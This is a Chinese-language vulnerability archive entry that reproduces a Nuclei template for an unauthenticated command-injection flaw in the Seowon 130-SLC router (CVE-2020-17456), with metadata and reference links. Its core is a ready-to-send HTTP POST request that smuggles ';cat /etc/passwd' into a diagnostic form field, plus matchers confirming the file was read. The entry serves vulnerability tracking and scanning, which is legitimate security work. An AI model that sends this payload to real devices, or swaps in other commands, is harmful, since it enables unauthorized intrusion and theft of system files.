---
title: 'seowon-router-rce: Seowon 130-SLC router - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Seowon 130-SLC router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seowon-router-rce.yaml
biupoc_url: https://poc.biu.life/ti/7aDRUPeD7yI5hAfOX6fWI0gHG0VOaAkhOtm5K67aRiOXZuxaY1spbKoHL5EHtMUhobPcLybUsFtfvszmL-9WZPBk0Z7RYWNI0Dx7AFDZsAM
references:
- https://www.exploit-db.com/exploits/50295
- https://www.sentinelone.com/vulnerability-database/cve-2020-17456/
- https://github.com/advisories/GHSA-6qx4-682c-qrhq
- https://www.cve.org/CVERecord?id=CVE-2020-17456
- https://maj0rmil4d.medium.com/seowon-slc-130-router-rce-unlocking-writeup-90854ae2eb0e
- https://www.exploit-db.com/exploits/48759
- https://nvd.nist.gov/vuln/detail/CVE-2020-17456
- https://debricked.com/vulnerability-database/vulnerability/CVE-2020-17456
- https://s4e.io/tools/seowon-intech-slc-130-slr-120s-remote-code-execution-cve-2020-17456
- https://pentest-tools.com/vulnerabilities-exploits/seowon-intech-slc-130-and-slr-120s-unauthenticated-remote-code-execution_2462
- https://github.com/Al1ex/CVE-2020-17456
- https://cxsecurity.com/issue/WLB-2020080052
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33784
- https://github.com/maj0rmil4d/Seowon-SlC-130-And-SLR-120S-Exploit
- https://www.checkpoint.com/advisory/cpai-2022-0216/
---

# seowon-router-rce: Seowon 130-SLC router - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7aDRUPeD7yI5hAfOX6fWI0gHG0VOaAkhOtm5K67aRiOXZuxaY1spbKoHL5EHtMUhobPcLybUsFtfvszmL-9WZPBk0Z7RYWNI0Dx7AFDZsAM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seowon 130-SLC router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seowon 130-SLC router lets remote attackers execute commands without authentication as admin users via the router ip & Port(if available) in the request.

## PoC

```yaml
id: seowon-router-rce

info:
  name: Seowon 130-SLC router - Remote Code Execution
  author: gy741
  severity: critical
  description: |
    Seowon 130-SLC router lets remote attackers execute commands without authentication as admin users via the router ip & Port(if available) in the request.
  reference:
    - https://www.exploit-db.com/exploits/50295
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: unauth,iot,edb,rce,seowon,router,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/diagnostic.html?t=201701020919
        Cookie: product=cpe; cpe_buildTime=201701020919; vendor=mobinnet; connType=lte; cpe_multiPdnEnable=1; cpe_lang=en; cpe_voip=0; cpe_cwmpc=1; cpe_snmp=1; filesharing=0; cpe_switchEnable=0; cpe_IPv6Enable=0; cpe_foc=0; cpe_vpn=1; cpe_httpsEnable=0; cpe_internetMTUEnable=0; cpe_opmode=lte; sessionTime=1631653385102; cpe_login=admin

        Command=Diagnostic&traceMode=trace&reportIpOnly=0&pingPktSize=56&pingTimeout=30&pingCount=4&ipAddr=&maxTTLCnt=30&queriesCnt=;cat /etc/passwd&reportIpOnlyCheckbox=on&btnApply=Apply&T=1631653402928

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a00463044022041af25ba01a088f312700085b28b9acbb6eff1a3f8a9392031ab351613a7230c022043b37b4fc291ac0aca07e8ede58b19367f8a4b5ed942ffd6da9c0ac21848a7ae:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seowon-router-rce-seowon-130-slc-router-remote-code-execution.yaml`](../../pocs/2025/2025_seowon-router-rce-seowon-130-slc-router-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seowon-router-rce.yaml
- https://www.exploit-db.com/exploits/50295
- https://www.sentinelone.com/vulnerability-database/cve-2020-17456/
- https://github.com/advisories/GHSA-6qx4-682c-qrhq
- https://www.cve.org/CVERecord?id=CVE-2020-17456
- https://maj0rmil4d.medium.com/seowon-slc-130-router-rce-unlocking-writeup-90854ae2eb0e
- https://www.exploit-db.com/exploits/48759
- https://nvd.nist.gov/vuln/detail/CVE-2020-17456
- https://debricked.com/vulnerability-database/vulnerability/CVE-2020-17456
- https://s4e.io/tools/seowon-intech-slc-130-slr-120s-remote-code-execution-cve-2020-17456
- https://pentest-tools.com/vulnerabilities-exploits/seowon-intech-slc-130-and-slr-120s-unauthenticated-remote-code-execution_2462
- https://github.com/Al1ex/CVE-2020-17456
- https://cxsecurity.com/issue/WLB-2020080052
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33784
- https://github.com/maj0rmil4d/Seowon-SlC-130-And-SLR-120S-Exploit
- https://www.checkpoint.com/advisory/cpai-2022-0216/
